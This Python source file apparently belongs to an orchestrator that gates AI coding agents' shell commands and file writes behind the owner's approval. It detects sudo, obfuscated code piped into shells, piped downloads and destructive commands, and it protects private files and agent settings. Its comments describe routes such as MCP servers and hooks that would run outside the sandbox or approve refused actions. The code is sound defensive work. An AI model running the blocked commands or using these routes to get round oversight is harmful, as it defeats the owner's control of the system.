# A runner's word after which its command stands (find's `-exec`, `uv run`, `pnpm exec`…).
RUNS_NEXT = frozenset({"-exec", "-execdir", "-ok", "-okdir", "run", "exec", "x", "dlx"})


def runs_elevated(command: str, cwd: str = "", depth: int = 0) -> bool:
    """Whether a line runs a command as root or as another user (ELEVATORS), as Ask first holds
    it: one standing as a command (past `env`, `nice`, `xargs`, `timeout`…, or after a runner's
    word: `find -exec`, `uv run`), in the line or in what it runs (`sh -c`, `eval`, a trap,
    `$(…)`; code it feeds a shell, read as a line of its own: a pipe, a here-string, `<(…)`, at's
    and batch's input, codes_fed, in what it runs too; a heredoc a shell reads), however its name
    is written (a path, quotes, a backslash); a command whose name the line makes (`S=sudo; $S …`,
    `$(echo sudo) …`) in a line that names one; systemd-run of the system's manager; osascript
    asked for administrator privileges. Only naming one (`which sudo`, `man sudo`) runs nothing
    as root. Code fed to a shell that can't be read (a file's, a variable's) isn't read here, and
    voids none of the rest (QA's E-2 on 0.1.81 RC2): fed_unknown holds it."""
    if SUDO_SAID.search(command):
        return True
    unquoted = squashed(command)
    if "\\" in command and not ELEVATOR_WORD.search(unquoted):
        unquoted += " " + squashed(PRINTED_BREAKS.sub(" ", command))
    admin = "osascript" in unquoted and bool(ADMIN_SCRIPT.search(unquoted))
    if not admin and not ELEVATOR_WORD.search(unquoted):
        return False
    if depth > MOST_NESTED:
        return True  # (Fed so deep, naming one: maybe it.)
    try:
        commands = line_commands(command)
    except TooComplexError:
        return True  # (Nested too deep to read, naming one.)
    shell = False
    for words, rest in commands:
        if looked_up(words):
            continue  # (`command -v sudo`: nothing it names runs.)
        standing = [*words[: max(0, len(words) - len(rest))], *rest[:1]]
        if any(program_of(word) in ELEVATORS for word in standing):
            return True
        if rest and program_of(rest[0]) == "systemd-run" and system_unit(rest):
            return True
        if rest and UNSETTLED.search(rest[0]):
            return True  # (A name the line makes, in a line naming one: maybe it.)
        if admin and rest and program_of(rest[0]) == "osascript":
            return True
        for before, word in itertools.pairwise(rest):
            if before in RUNS_NEXT and program_of(word) in ELEVATORS:
                return True
        shell = shell or (bool(rest) and program_of(rest[0]) in FED_SHELLS | FED_LATER)
    try:
        found = codes_fed(command)
    except TooComplexError:
        return True  # (Too long to read whole, naming one.)
    # (What can be read of it, and what `sh -c`, eval, a trap and its substitutions run, for the
    # code they feed a shell in turn: `bash -c "sh <<< '…'"`, QA's E-1r on 0.1.81 RC2.)
    texts = [] if found is None else [*found.texts, *found.scripts, *found.inside]
    if shell and "<<" in command:
        texts += [body for body, _ in heredocs(command)[1]]
    # (Each code once: the same code fed again, `echo ls | sh` 3,571 times over, reads the same.)
    return any(runs_elevated(text, cwd, depth + 1) for text in dict.fromkeys(texts))


def system_unit(rest: Sequence[str]) -> bool:
    """Whether `systemd-run` (rest[0]) runs its command in the system's manager, as root or as
    the user it is given: unless its options before the command say `--user`."""
    for word in rest[1:]:
        if word == "--user":
            return False
        if not word.startswith("-"):
            break
    return True


# With Ask first, a shell fed code that can't be read whole waits for the owner's OK (QA's E-2 and
# E-3 on 0.1.81 RC2: one such voided the reading of the rest of its line, and code made as the
# line runs, `… | base64 -d | sh`, ran with no card), as a Slack reader's network check asks for
# it: what it runs may run sudo.
FED_UNKNOWN = "a shell fed code that can't be read, which may run sudo"


def fed_unknown(command: str, cwd: str = "", depth: int = 0) -> bool:
    """Whether a line feeds a shell code that can't be read whole, in it or in what it runs (`sh
    -c`, eval, a trap, substitutions, code it feeds a shell), MOST_NESTED deep: on its input or as
    a file the line makes (codes_fed: a file's, a variable's, another program's, `cat s.sh | sh`,
    `bash <<< "$C"`, `… | base64 -d | sh`, `source <(npm completion)`; what printf or echo make
    of escapes or a format), or as code a shell is given whose command a substitution or a
    variable makes (`sh -c "$(…)"`, `eval "$C"`: names_made; a heredoc's too). A line that
    doesn't parse, or is too long to, where it names a shell (as feeds_shell reads it). Only a
    line that may feed a shell is parsed for it (may_feed)."""
    if not may_feed(command):
        return False
    if depth > MOST_NESTED:
        return True
    try:
        found = codes_fed(command)
    except TooComplexError:
        found = None
    if found is None:
        return fed_named(squashed(command))
    if found.unknown:
        return True
    # (A download a shell runs is Ask first's own, as before, on its own card Autopilot may allow:
    # piped_download, download_run. One they don't hold isn't: `curl … | dash`.)
    if found.fetched and not (piped_download(command) or download_run(command)):
        return True
    fed = dict.fromkeys([*found.texts, *found.bodies, *found.scripts])
    made = [text for text in fed if names_made(text)]
    if made and not (
        all(text == MADE_UP for text in made)
        and all(DOWNLOADED.match(body) for body in found.inside)
        and download_run(command)
    ):
        return True  # (But `sh -c "$(curl …)"`, a download's code, as before.)
    return any(fed_unknown(text, cwd, depth + 1) for text in dict.fromkeys([*fed, *found.inside]))


def names_made(code: str) -> bool:
    """Whether code a shell is given runs a command whose name a substitution or a variable makes
    (`$C`, `$(…)`, made_up; but a lookup, `command -v $C`, and a case's patterns): what it runs
    can't be read."""
    if not NAME_MADE_HINT.search(code):
        return False  # (No name of it can be made: made_up needs one of these.)
    if not CODE_BREAKS.search(code):
        first = code.split(maxsplit=1)[0] if code.strip() else ""
        if first and "=" not in first and first not in NAME_PASSES:
            return NAME_MADE_HINT.search(first) is not None  # (One command: its name, plain.)
    parsed = shell_commands(marked(code))
    if parsed is None:
        return False
    patterns = False
    for joiner, words in parsed[0]:
        patterns = case_ends(joiner) or (patterns and joiner == "|")
        if patterns or looked_up(words):
            continue
        name, _ = command_name(unwrapped(words)[0])
        if name and made_up(name):
            return True
    return False


# What a line may feed a shell with, for a first look before fed_unknown parses it (a line of
# ordinary work is parsed for none of it): a pipe or a redirection of its input (`|`, `<`, zsh's
# `=(`), what it writes into `>(…)`, a coprocess, into a shell, `source`, at or batch, or a
# command whose name the line makes (`$`, a backquote, a glob or braces: made_up); or code given
# to a shell, eval, a trap, env's `-S`, fish's `--command` or an alias (FED_GIVEN, as a word of
# its own) and a name the line may make in it. An option's word is
# taken whole once its c or s is seen ahead (`\w++`, nothing given back: `-ccc….` read once, not
# again from each letter, the word's square).
FED_INTO = re.compile(r"[|<]|[=>]\(|\bcoproc\b")
FED_LATER_NAMED = re.compile(r"(?<![\w.-])(?:at|batch|parallel)(?![\w.-])")
FED_GIVEN = re.compile(
    r"(?:^|[\s;&|(){}`])(?:eval|trap|alias|-(?=\w*[cs])\w++|--split-string|--command)"
    r"(?=[\s;&|()]|$)|(?:aliases|functions)\["
)
NAME_MADE_HINT = re.compile(r"[$`{*?\[\x00]")
# What a substitution runs that downloads (download_run's: `$(curl …)`).
DOWNLOADED = re.compile(r"\s*(?:sudo\s+)?(?:curl|wget)\b")
# Code of one simple command, written with none of these, names its command by its first word
# but where that is an assignment, a reserved word or one that runs the word after it (names_made
# reads those as the shell does).
CODE_BREAKS = re.compile(r"[;&|()\n`{}'\"\\]")
NAME_PASSES = KEYWORDS | WRAPPERS | frozenset(FED_WRAPPERS)


def may_feed(text: str) -> bool:
    """Whether a line may feed a shell code (fed_unknown's first look, in its text: see FED_INTO,
    FED_GIVEN), so that a line of ordinary work isn't parsed for it."""
    made = NAME_MADE_HINT.search(text) is not None
    into = FED_INTO.search(text) is not None
    if not (into or made):
        return False
    unquoted = squashed(text)
    if into and (made or fed_named(unquoted) or FED_LATER_NAMED.search(unquoted)):
        return True
    return made and FED_GIVEN.search(unquoted) is not None


# v0.1.42's rule for what harms the system, a text match (`\bshutdown\b`…); and a command so
# named in another case, which macOS's file system runs as it (`SHUTDOWN -h now`: QA's E-5 on
# 0.1.81 RC3), read only where the line's text says one in some case, and as a command: a word
# of a message in capitals (`git commit -m "Reboot …"`) runs as before.
SYSTEM_HARM = re.compile(r"\b(mkfs|diskutil\s+erase|shutdown|reboot)\b")
SYSTEM_HARMS = "system-level destructive command"


def harms_system(command: str, cwd: str = "") -> bool:
    """Whether a line says what harms the system (SYSTEM_HARM) in its text, or runs a command so
    named in another case or spelling (its name as the system finds it, program_of, and its first
    word: folded)."""
    if SYSTEM_HARM.search(command):
        return True
    if not SYSTEM_HARM.search(folded(command)):
        return False
    try:
        commands = line_commands(command)
    except TooComplexError:
        return True  # (Nested too deep to read, saying one.)
    return any(
        rest and SYSTEM_HARM.match(" ".join([program_of(rest[0]), *map(folded, rest[1:2])]))
        for _, rest in commands
    )


# Commands a worker may not run on its own; it must ask the owner through the Router. Each
# check is given the command line and the folder it runs in.
DANGEROUS: list[tuple[Callable[[str, str], bool], str]] = [
    (matches(SUDO_SAID.pattern), SUDO_REFUSED),
    (recursive_delete, "recursive delete of home or root"),
    (too_complex, TOO_COMPLEX),
    (pushes_forced, "force push"),
    (pushes_default, "push to the default branch"),
    (pushes_unknown, UNREADABLE_PUSH),
    (fed_script, FED_SCRIPT),
    (gh_says("pr", frozenset({"merge", "close", "review", "comment"})), PR_WRITES),
    (
        gh_says("issue", frozenset({"close", "comment", "delete", "edit"})),
        "changing issues as the owner",
    ),
    (piped_download, "piping a download into a shell"),
    (download_run, "running a download in a shell"),
    (harms_system, SYSTEM_HARMS),
    # (Last: a line v0.1.80 held for another reason, or refused outright, is said as before.)
    (runs_elevated, SUDO_REFUSED),
    (fed_unknown, FED_UNKNOWN),
]


GH_API = re.compile(r"\b(?i:gh)\s+api\b([^;&|\n]*)")  # (gh's name in any case: GH_SAID.)


GH_METHOD = re.compile(r"(?:^|\s)(?:-X|--method)[\s=]*([A-Za-z]+)")


GH_FIELDS = re.compile(r"(?:^|\s)(?:-f|-F|--field|--raw-field|--input)(?:[\s=]|$)")


def gh_api_said(command: str) -> list[str]:
    """What each `gh api` write of a line does, for Ask first's card (the owner's real counts,
    0.1.77): its method and endpoint (`POST repos/o/r/labels`), saying where gh sends a POST of
    itself (fields or a body given: `-X GET` reads)."""
    said: list[str] = []
    for match in GH_API.finditer(command):
        arguments = match.group(1)
        try:
            words = shlex.split(arguments)
        except ValueError:
            words = arguments.split()
        method, endpoint, fields, _, inputs, _ = gh_api_options(words)
        if method.upper() in GH_API_READS or not (method or fields or inputs):
            continue
        implied = "" if method else " (fields given: gh sends a POST; `-X GET` reads)"
        said.append(f"{(method or 'POST').upper()} {endpoint or '?'}{implied}")
    return said or ["a write it can't read whole"]


def gh_api_writes(command: str) -> bool:
    """gh api defaults to POST as soon as fields or an input body are given."""
    for match in GH_API.finditer(command):
        arguments = match.group(1)
        if method := GH_METHOD.search(arguments):
            if method.group(1).upper() != "GET":
                return True
        elif re.search(r"\bgraphql\b", arguments):
            if "mutation" in arguments.lower():
                return True
        elif GH_FIELDS.search(arguments):
            return True
    return False


def within(path: str, root: str) -> bool:
    try:
        return Path(path).expanduser().resolve().is_relative_to(Path(root).expanduser().resolve())
    except (OSError, ValueError):
        return False


# Chief of Staff's private files for other agents' workers (a Claude worker's MCP configuration,
# with its servers' headers and variables, and its system prompt: 0600). Never a worker's to read
# or change, whatever it may do otherwise (Runtime.private_folders).
PRIVATE_FILES = "Chief of Staff's private files are not a worker's to read or change"


def private_denial(request: Any, folders: list[str]) -> str | None:
    """Why a session may not do this: it reads or writes in Chief of Staff's private folders, or
    its command names one (by its path, its real path or its last parts); None otherwise."""
    if not folders:
        return None
    kind = getattr(request, "kind", "")
    paths: list[str] = []
    if kind in ("read", "write"):
        paths = [
            str(getattr(request, name, "") or "") for name in ("resolved_path", "path", "file_name")
        ]
    elif kind == "shell":
        text = str(getattr(request, "full_command_text", "") or "")
        if any(token in text for folder in folders for token in private_tokens(folder)):
            return PRIVATE_FILES
        paths = [str(path) for path in getattr(request, "possible_paths", None) or []]
        paths += [str(path) for path in (getattr(request, "resolved_paths", None) or {}).values()]
    if any(path and within(path, folder) for path in paths for folder in folders):
        return PRIVATE_FILES
    return None


def private_tokens(folder: str) -> set[str]:
    """How a command may name a private folder: its path, its real path, and its last three
    parts (agents/claude/private), which name it from its data folder or from anywhere above."""
    parts = Path(folder).parts[-3:]
    return {folder, os.path.realpath(folder), "/".join(parts)}


def written_file(cwd: str, request: Any) -> str:
    target = getattr(request, "resolved_path", None) or getattr(request, "file_name", "") or ""
    if cwd and target and not Path(target).is_absolute():
        target = str(Path(cwd) / target)
    if cwd and target and within(target, cwd):
        return os.path.relpath(target, cwd)
    return target


# A repository's own Copilot configuration, which Copilot loads only in a folder it trusts (a
# worktree of a trusted repository is trusted too), from the working directory up to the
# repository's top: hooks (one can approve what Chief of Staff would refuse), MCP and language
# servers (their commands run outside the worker's sandbox), plugins and extensions. Copilot also
# runs the hooks of Claude's settings. Checked on the Copilot CLI (scripts in its security
# review); the contract test reads the installed CLI's help for others (KNOWN_UNGATED there).
REPOSITORY_SETTINGS = (
    ".mcp.json",
    ".github/mcp.json",
    ".github/lsp.json",
    ".github/hooks",
    ".github/copilot",
    ".github/extensions",
    ".github/agents",
    ".claude/settings.json",
    ".claude/settings.local.json",
    ".claude/agents",
)
# Of those, what Copilot loads by itself mid-session, with no tool call and no session start or
# resume: it watches its MCP servers' files and starts a server added there within seconds,
# outside the worker's sandbox (checked on the Copilot CLI 1.0.100 and 1.0.112). A sandboxed
# worker's commands may never write these in its own folder; the others load only as a session
# starts or resumes, which Chief of Staff's check precedes, or through a tool (hooks, plugins,
# extensions, language servers, custom agents), which its pre-tool check sees first.
SANDBOX_HELD = (".mcp.json", ".github/mcp.json")
# Codex's own (a trusted folder's rules, MCP servers, environment, model, hooks).
CODEX_SETTINGS = (".codex",)
# Claude Code's own, of those (2.1.322): what it loads from a folder as its process starts there
# (a worker's, resumed; the owner's own in a terminal): its settings (hooks, apiKeyHelper,
# permissions, MCP and plugin switches), MCP servers and subagents (with their hooks and
# servers). Its skills, commands and CLAUDE.md stay a worker's to write.
CLAUDE_SETTINGS = (
    ".mcp.json",
    ".claude/settings.json",
    ".claude/settings.local.json",
    ".claude/agents",
)
# Every agent's: what a folder's snapshot holds (settings_guard).
AGENT_SETTINGS = REPOSITORY_SETTINGS + CODEX_SETTINGS
RUN_WRITE = (
    "The repository's agent settings run this file (a hook's script, a server's): a change to it "
    "would run outside Chief of Staff's checks, so workers don't write it. Leave that change to "
    "the owner: put it in your report (the file and its new text), or in the PR's description."
)
SETTINGS_WRITE = (
    "A coding agent loads this file as the repository's own settings (hooks, MCP servers, "
    "agents), outside Chief of Staff's checks: workers don't write it. Leave that change to "
    "the owner: put it in your report (the file and its new text), or in the PR's description."
)


def repository_settings(path: str) -> bool:
    """Whether a path is (or is in) one of the repository settings an agent loads in a trusted
    folder, by its path or where its links lead; names compared as a case-insensitive file
    system compares them (macOS's, Windows'), NFC or NFD."""
    for spelled in {path, os.path.realpath(path)}:
        parts = tuple(unicodedata.normalize("NFC", part).casefold() for part in Path(spelled).parts)
        for name in AGENT_SETTINGS:
            gated = tuple(name.casefold().split("/"))
            if any(parts[i : i + len(gated)] == gated for i in range(len(parts))):
                return True
    return False


def settings_write(row: dict, request: Any, ran: Iterable[str] = ()) -> str | None:
    """Why a worker may not write this file: it is a repository setting Copilot would load from
    its next turn or start, or a file such a setting runs (`ran`: a hook's script, held with
    them), which a hook would run at once (any worker, also one acting without permission
    checks)."""
    if row["role"] != WORKER or getattr(request, "kind", "") != "write":
        return None
    target = getattr(request, "resolved_path", None) or getattr(request, "file_name", "") or ""
    if target and not Path(target).is_absolute():
        target = str(Path(row["cwd"] or ".") / target)
    if not target:
        return None
    if repository_settings(target):
        return SETTINGS_WRITE
    real = os.path.realpath(target)
    if any(real == os.path.realpath(path) for path in ran):
        return RUN_WRITE
    return None


# 0.1.76 RC2 (live K9): an agent's file tools write as its commands do. Every path a write
# request names is checked, each as a write of its own (write_paths): its file, its resolved path,
# and each file edit's paths before and after (a move deletes its source and writes where it
# goes: Copilot's `fileEdits`; a move with none, by its diff's `diff --git a… b…`), none skipped;
# one whose move can't be read is refused.
MOVE_UNREAD = "a move whose paths can't be read: what it deletes and where it writes can't be told"
MOVE_UNREAD_SAID = "Move it with `mv` in a command, or change the file where it is."
DIFF_HEADER = re.compile(
    r'^diff --git (?:a(\S+) b(\S+)|"a((?:[^"\\]|\\.)*)" "b((?:[^"\\]|\\.)*)")$', re.MULTILINE
)


def write_paths(request: Any) -> list[str] | None:
    """Every path a write request names (the block above), in order, once; None for a move whose
    paths can't be read."""
    groups = write_groups(request)
    if groups is None:
        return None
    return list(dict.fromkeys(path for group in groups for path in group if path))


def write_groups(request: Any) -> list[tuple[str, ...]] | None:
    """Each path a write request names (write_paths), as its readings: its file, resolved path
    and its edits' paths before and after, each one; where its edits don't name them (none, or
    a move's with no source), the paths its diff's header names (live RC2 part 2, F-4: read
    from the session's folder, Copilot's full paths with a `/` dropped were the owner's
    checkout): as written where the header's destination is the request's own file in full
    (Copilot's), else as written and as git's `a/` prefix has them, from the checkout that
    holds the request's file, never the session's folder. None for a move whose paths can't
    be read."""
    paths: list[str] = []
    for name in ("file_name", "resolved_path", "path"):
        if value := getattr(request, name, None):
            paths.append(str(value))
    edits = getattr(request, "file_edits", None) or []
    moving = "move" in str(getattr(request, "intention", "") or "").casefold()
    edited, sourced = [], False
    for edit in edits:
        sides = [edit.get(side) if isinstance(edit, dict) else getattr(edit, side, None)
                 for side in ("before", "after")]  # fmt: skip
        named = [
            str(side.get("path") if isinstance(side, dict) else getattr(side, "path", "") or "")
            for side in sides
            if side
        ]
        edited += [path for path in named if path]
        sourced = sourced or len([path for path in named if path]) == 2
        moving = moving or len(set(named)) > 1
    groups: list[tuple[str, ...]] = [(path,) for path in paths + edited]
    if edited and (sourced or not moving):
        return groups  # (Its edits name its paths: its header is not read.)
    pair = header_paths(str(getattr(request, "diff", "") or ""), paths[:1])
    if not pair:
        return None if moving else groups
    whole = bool(paths) and pair[1] == paths[0] and Path(paths[0]).is_absolute()
    top = "" if whole else checkout_holding(paths[0] if paths else "")
    for found in pair:
        if whole:
            groups.append((found,))
        elif top:
            groups.append((found, str(Path(top) / found.lstrip("/"))))
        elif pair[0] != pair[1] or moving:
            return None  # (A move's source, from no checkout it is read from: not read.)
    return groups


# A write as its card shows it, at most (0.1.77, R4: write_shown).
MOST_WRITE_SHOWN = 20_000


def write_named(request: Any) -> list[str]:
    """The paths a write request names, each once, as given (write_groups' first readings; its
    file when they can't be read)."""
    groups = write_groups(request) or [
        (str(getattr(request, "resolved_path", None) or getattr(request, "file_name", "") or ""),)
    ]
    return list(dict.fromkeys(group[0] for group in groups if group and group[0]))


def write_key(request: Any) -> str:
    """What a write is, for its card and the owner's OK of it (approvals: 0.1.77, R4): the paths
    it names (write_named), and a digest of what it writes as its agent gives it: Copilot's diff,
    new contents and edits, Codex's diff, Claude's tool input (`content`)."""
    edits = [
        edit.to_dict() if hasattr(edit, "to_dict") else edit
        for edit in getattr(request, "file_edits", None) or []
    ]
    written = json.dumps(
        [
            str(getattr(request, "diff", "") or ""),
            str(getattr(request, "new_file_contents", "") or ""),
            str(getattr(request, "content", "") or ""),
            edits,
        ],
        sort_keys=True,
        default=str,
    )
    digest = hashlib.sha256(written.encode()).hexdigest()[:16]
    return f"write {' '.join(write_named(request))} ({digest})"


def write_shown(request: Any) -> str:
    """A write as its card shows it (write_whole), cut past MOST_WRITE_SHOWN."""
    shown = write_whole(request)
    return shown if len(shown) <= MOST_WRITE_SHOWN else shown[:MOST_WRITE_SHOWN] + "…"


def write_whole(request: Any) -> str:
    """A write as the owner reads it: what it does (its intention), each path it names, a move
    from its source to its destination and that its source is removed (0.1.77 page QA, P77-2),
    then what it writes (its diff, else its new contents, else its tool's input)."""
    intention = str(
        getattr(request, "intention", "") or getattr(request, "tool_name", "") or "Write"
    )
    body = next(
        (
            text
            for name in ("diff", "new_file_contents", "content")
            if (text := str(getattr(request, name, "") or ""))
        ),
        "",
    )
    if moved := write_move(request):
        source, destination = moved
        head = f"{intention}: from {source} to {destination}; {source} is removed"
    else:
        head = f"{intention}: {', '.join(write_named(request))}"
    return head + (f"\n\n{body}" if body else "")


def write_move(request: Any) -> tuple[str, str] | None:
    """A move's source and destination, as its edits name them (the source before, the
    destination after), else as its diff's header does in full (Copilot's); None for a write
    that moves nothing, or a move read no other way (its paths are listed then)."""
    for edit in getattr(request, "file_edits", None) or []:
        sides = [edit.get(side) if isinstance(edit, dict) else getattr(edit, side, None)
                 for side in ("before", "after")]  # fmt: skip
        named = [
            str(side.get("path") if isinstance(side, dict) else getattr(side, "path", "") or "")
            for side in sides
        ]
        if all(named) and named[0] != named[1]:
            return named[0], named[1]
    file = str(getattr(request, "file_name", "") or "")
    pair = header_paths(str(getattr(request, "diff", "") or ""), [file] if file else [])
    if len(pair) == 2 and pair[0] != pair[1] and all(Path(path).is_absolute() for path in pair):
        return pair[0], pair[1]
    return None


def write_where(request: Any) -> str:
    """The folder a write goes to, as its card says it (P77-2: not the worker's own): its
    destination's for a move, else its first path's; "" when it names none in full."""
    moved = write_move(request)
    named = [moved[1]] if moved else write_named(request)
    first = next((path for path in named if Path(path).is_absolute()), "")
    return str(Path(first).parent) if first else ""


def checkout_holding(path: str) -> str:
    """The checkout (a folder with a `.git`) a file is in, the nearest; "" for none, or a path
    not in full."""
    if not path or not Path(path).is_absolute():
        return ""
    folder = Path(os.path.normpath(path)).parent
    for place in (folder, *folder.parents):
        if os.path.lexists(place / ".git"):
            return str(place)
    return ""


def header_paths(diff: str, named: Sequence[str]) -> list[str]:
    """A diff's `diff --git a<source> b<destination>` paths: quoted as git quotes them, unquoted
    with no space, or unquoted ending in the path the request names (`named`: its file, as
    Copilot's move names its destination, spaces and all); [] where none is read."""
    for line in diff.splitlines():
        if not line.startswith("diff --git "):
            continue
        header = DIFF_HEADER.match(line)
        if header and header.group(3) is not None:
            read = [quoted_path(found) for found in header.groups()[2:]]
            return [found for found in read if found is not None] if None not in read else []
        for name in named:
            if name and line.startswith("diff --git a") and line.endswith(f" b{name}"):
                return [line[len("diff --git a") : -len(f" b{name}")], name]
        return list(header.groups()[:2]) if header else []
    return []


def quoted_path(text: str) -> str | None:
    """A path git quotes in a diff's header (C escapes, octal bytes), as written; None where it
    can't be read."""
    try:
        return (
            text.encode("latin-1", "backslashreplace")
            .decode("unicode_escape")
            .encode("latin-1")
            .decode("utf-8")
        )
    except (UnicodeError, ValueError):
        return None


OWNERS_CHECKOUT = (
    "This folder is the owner's own checkout: nothing is written there. To change it or run "
    "what writes files (installs, builds, tests), add_repo it: you get your own worktree and "
    "branch, and work there (for a task that changes nothing, say in your report what you would "
    "change instead)."
)
OWNERS_CHECKOUT_ASK = (
    "This runs a program Chief of Staff can't read on files in the owner's own checkout, where "
    'nothing is written: if it only reads them, ask the owner with report(status="question"). '
    "To change them or run what writes files (installs, builds, tests), add_repo it: you get "
    "your own worktree and branch, and work there."
)
# What a worker hears instead of those, for a shell command, once it has its own copy of that
# checkout (Runtime.own_copy): one made then (OWN_COPY: `left_out`, what could not be copied
# in, as a sentence), or a worktree of that repository it had (OWN_WORKTREE).
OWN_COPY = (
    "The same command was not run in the owner's checkout; your own copy of it (same commit, "
    "with the owner's uncommitted changes) is ready at {path}; run it there.{left_out} That "
    "changes nothing of the owner's, so it is fine even for a task that says not to change any "
    "files."
)
OWN_WORKTREE = (
    "The same command was not run in the owner's checkout; your own worktree of it is at "
    "{path}; run it there. That changes nothing of the owner's, so it is fine even for a task "
    "that says not to change any files."
)
# What a worker hears of an edit in the owner's checkout its own worktree was made from.
OWNERS_CHECKOUT_TREE = (
    "This file is in the owner's own checkout: nothing is written there. Your own worktree of "
    "it is at {path}; change files there."
)
# What a shell command line does in a checkout of the owner's given only to read: see
# checkout_write.
CHECKOUT_WRITES, CHECKOUT_ASKS = "writes", "asks"
# Programs that write none of the files they name (only where their output is redirected).
CHECKOUT_READERS = (READERS - {"git", "sed", "perl", "awk", "gawk", "source", "."}) | frozenset(
    {"sleep", "pwd", "which", "type", "whereis", "date", "uname", "id", "whoami", "hostname",
     "printenv", "du", "df", "tree", "column", "fold", "fmt", "rev", "tac", "paste", "join",
     "expand", "unexpand", "look", "tr", "sum", "seq", "yes", "expr", "ps", "pgrep", "lsof",
     "kill", "pkill", "history", "jobs", "wait", "exit", "return", "break", "continue",
     "shift", "export", "unset", "set", "shopt", "local", "declare", "typeset", "readonly",
     "let", "read", "getopts", "hash", "alias", "unalias", "popd", "dirs", "nproc", "sysctl",
     "sw_vers", "locale", "tput", "clear", "uptime", "free", "vm_stat", "env", "diff3",
     "sdiff", "numfmt", "factor", "shuf", "tsort", "fd", "zcat", "zgrep", "zless", "bzcat",
     "xzcat", "lz4cat", "iconv", "gh", "[", "[[", "test", "true", "false", ":"}
)  # fmt: skip
# Programs whose every argument is a file they write, move or remove.
CHECKOUT_MAKERS = frozenset(
    {"rm", "rmdir", "unlink", "touch", "mkdir", "shred", "mkfifo", "mknod", "tee", "gzip",
     "gunzip", "bzip2", "bunzip2", "xz", "unxz", "zstd", "lz4", "truncate", "mktemp", "chflags",
     "setfacl", "xattr", "mv", "compress", "uncompress", "srm", "trash"}
)  # fmt: skip
# Their first argument is what they set (a mode, an owner), the rest the files.
CHECKOUT_MODES = frozenset({"chmod", "chown", "chgrp", "chattr"})
# Their last argument is where they write (or `-t DIR`).
CHECKOUT_COPIERS = frozenset({"cp", "install", "ln", "rsync", "scp", "ditto", "rclone"})
# Installs, builds, tests and what runs them: they write in the folder they run in.
CHECKOUT_BUILDERS = frozenset(
    {"npm", "npx", "pnpm", "pnpx", "yarn", "bun", "bunx", "deno", "pip", "pip3", "pipx", "uv",
     "uvx", "poetry", "pipenv", "pdm", "hatch", "rye", "pixi", "conda", "mamba", "micromamba",
     "cargo", "rustup", "go", "make", "gmake", "cmake", "ninja", "meson", "gradle", "gradlew",
     "mvn", "mvnw", "ant", "bazel", "bazelisk", "sbt", "dotnet", "swift", "xcodebuild", "pytest",
     "py.test", "tox", "nox", "pre-commit", "ruff", "black", "isort", "prettier", "eslint",
     "tsc", "jest", "vitest", "mypy", "pyright", "coverage", "bundle", "rake", "gem",
     "composer", "mix", "stack", "cabal", "flutter", "dart", "terraform", "tofu", "pod",
     "mise", "asdf", "volta", "corepack", "maturin", "twine", "lerna", "nx", "turbo",
     "webpack", "vite", "rollup", "esbuild", "babel", "jupyter", "sphinx-build", "mkdocs",
     "hugo", "jekyll", "rails", "django-admin", "alembic", "venv", "virtualenv", "build",
     "unittest", "nose2", "behave", "playwright", "cypress"}
)  # fmt: skip
# What a builder is asked that writes nothing where it runs: its version, its help, a list.
CHECKOUT_BUILDER_READS = frozenset(
    {"--version", "-V", "--help", "-h", "help", "version", "list", "ls", "show", "view", "info",
     "outdated", "freeze", "doc", "metadata", "search", "why", "explain"}
)  # fmt: skip
# Options of a builder whose value is the folder it runs in.
CHECKOUT_FOLDER_OPTIONS = frozenset(
    {"-C", "--directory", "--prefix", "--cwd", "--project", "--project-dir", "--root",
     "--manifest-path", "--dir", "--chdir", "--working-directory"}
)  # fmt: skip
# Programs that run another one (past their options): what that one does counts.
CHECKOUT_WRAPPERS = frozenset(
    {"env", "nice", "nohup", "stdbuf", "time", "command", "builtin", "exec", "caffeinate",
     "sudo", "doas", "ionice", "chrt", "taskset", "timeout", "xargs", "watch", "unbuffer",
     "flock", "setsid"}
)  # fmt: skip
# Their options that take a value (given apart).
CHECKOUT_WRAPPER_VALUED = frozenset(
    {"-n", "-u", "-o", "-e", "-i", "-I", "-L", "-P", "-d", "-E", "-s", "-k", "-c", "-t", "-g",
     "-a", "--signal", "--kill-after", "--max-args", "--max-procs", "--delimiter", "-S",
     "--user", "--group"}
)  # fmt: skip
# git's commands that change nothing of a checkout: its work tree, index or branches (fetch
# and push move remote branches only; where a push goes is checked on its own). With
# --output, what they write is read.
GIT_READS_ONLY = frozenset(
    {"status", "diff", "show", "log", "blame", "annotate", "grep", "ls-files", "ls-tree",
     "ls-remote", "cat-file", "rev-parse", "rev-list", "shortlog", "describe", "for-each-ref",
     "show-ref", "show-branch", "merge-base", "name-rev", "count-objects", "help", "version",
     "var", "check-ignore", "check-attr", "check-ref-format", "whatchanged", "range-diff",
     "fetch", "verify-commit", "verify-tag", "cherry", "diff-tree", "diff-files", "diff-index",
     "get-tar-commit-id", "fsck", "difftool", "push", "send-pack"}
)  # fmt: skip
# git's commands that only list or show when given one of these words, or (GIT_BARE_LISTS)
# none and only GIT_LIST_OPTIONS.
GIT_LISTING = {"branch": (), "tag": (), "stash": ("list", "show"), "worktree": ("list",),
               "remote": ("show", "get-url"), "reflog": ("show", "exists"),
               "notes": ("list", "show"), "submodule": ("status", "summary"),
               "sparse-checkout": ("list",), "lfs": ("ls-files", "status", "env", "version"),
               "bisect": ("log", "visualize", "view")}  # fmt: skip
GIT_BARE_LISTS = frozenset({"branch", "tag", "remote", "reflog", "notes", "submodule"})
GIT_LIST_OPTIONS = frozenset(
    {"-a", "--all", "-r", "--remotes", "-l", "--list", "-v", "-vv", "--verbose",
     "--show-current", "--contains", "--no-contains", "--merged", "--no-merged", "--points-at",
     "--sort", "--format", "--column", "--no-column", "--color", "--no-color", "-n",
     "--ignore-case", "--abbrev", "-q", "--quiet", "--cached", "--recursive"}
)  # fmt: skip
GIT_CHANGES = frozenset(
    {"add", "am", "apply", "bisect", "branch", "checkout", "cherry-pick", "clean", "commit",
     "config", "gc", "merge", "mv", "notes", "prune", "pull", "read-tree", "rebase", "replace",
     "repack", "reset", "restore", "revert", "rm", "sparse-checkout", "stash", "submodule",
     "switch", "symbolic-ref", "tag", "update-index", "update-ref", "worktree", "checkout-index",
     "merge-file", "maintenance", "lfs", "filter-branch", "filter-repo", "commit-tree",
     "hash-object", "write-tree", "remote", "reflog", "pack-refs", "prune-packed",
     "commit-graph", "multi-pack-index", "rerere", "mergetool", "stage", "unpack-objects",
     "index-pack", "fast-import", "init", "clone", "format-patch"}
)  # fmt: skip
# Interpreters: a program not known, but `-m TOOL` runs that tool (a builder: pytest, pip);
# with a script, that script is the program they run.
